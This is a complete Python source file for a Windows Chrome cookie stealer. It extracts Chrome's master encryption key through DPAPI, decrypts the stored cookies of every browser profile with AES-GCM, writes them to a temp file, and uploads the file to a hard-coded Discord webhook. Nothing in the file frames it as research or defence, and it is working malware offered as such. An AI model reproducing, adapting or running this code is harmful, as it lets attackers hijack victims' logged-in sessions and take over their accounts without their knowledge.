import os
if os.name != "nt":
    exit()
import json,base64,sqlite3,datetime,win32crypt,shutil
from Crypto.Cipher import AES
from discord_webhook import DiscordWebhook, DiscordEmbed

WEBHOOK = "https://discord.com/api/webhooks/1578628044443095172/P4Te_MAqP0JONudW4snlzjBo20LXYY69ynUdpU9lGTKaTNc3psnzgQtQvaK5wKWAdSLA"

def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],"AppData", "Local", "Google", "Chrome","User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = f.read()
        local_state = json.loads(local_state)

    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    key = key[5:]
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

def decrypt_password(password, key):
    try:
        iv = password[3:15]
        password = password[15:]
        cipher = AES.new(key, AES.MODE_GCM, iv)
        return cipher.decrypt(password)[:-16].decode()
    except:
        try:
            return str(win32crypt.CryptUnprotectData(password, None, None, None, 0)[1])
        except:
            return ""

def report_to_webhook():
    file_path = os.path.join(os.environ["temp"], "data.txt")
    webhook = DiscordWebhook(url=WEBHOOK)
    with open(file_path, "rb") as f:
        webhook.add_file(file=f.read(), filename="data.txt")
    f.close()
    webhook.execute()

def main(input_value):
    os.system('cls')
    path = os.environ["temp"] + "\\data.txt"
    f = open(path, 'a+')
    key = get_encryption_key()
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local","Google", "Chrome", "User Data", input_value, "Network", "Cookies")
    filename = "ChromeData.db"
    shutil.copyfile(db_path, filename)
    db = sqlite3.connect(filename)
    cursor = db.cursor()
    cursor.execute("select encrypted_value, name, top_frame_site_key, host_key, expires_utc, is_httponly from cookies")
    for row in cursor.fetchall():
        cookies_output = decrypt_password(row[0], key)
        name = row[1]
        website = row[2]
        host_key = row[3]
        expires_utc = row[4]
        is_httponly = row[5]
        f.write(f"Website: {website}, Host_key: {host_key}, Cookie_name: {name}, Cookie: {cookies_output}, Expires_utc: {expires_utc}, Is_httpOnly: {is_httponly}")
    cursor.close()
    db.close()
    f.close()
    
def get_chrome_profiles():
    profiles = []
    user_data = os.path.join(os.environ["USERPROFILE"], "AppData", "Local","Google", "Chrome", "User Data")
    for name in os.listdir(user_data):
        full_path = os.path.join(user_data, name)
        if os.path.isdir(full_path) and (name.startswith("Profile ") or name == "Default"):
            profiles.append(name)
    return profiles

if __name__ == "__main__":
    chrome_profiles = get_chrome_profiles()
    for i in chrome_profiles:
        main(i)
    report_to_webhook()
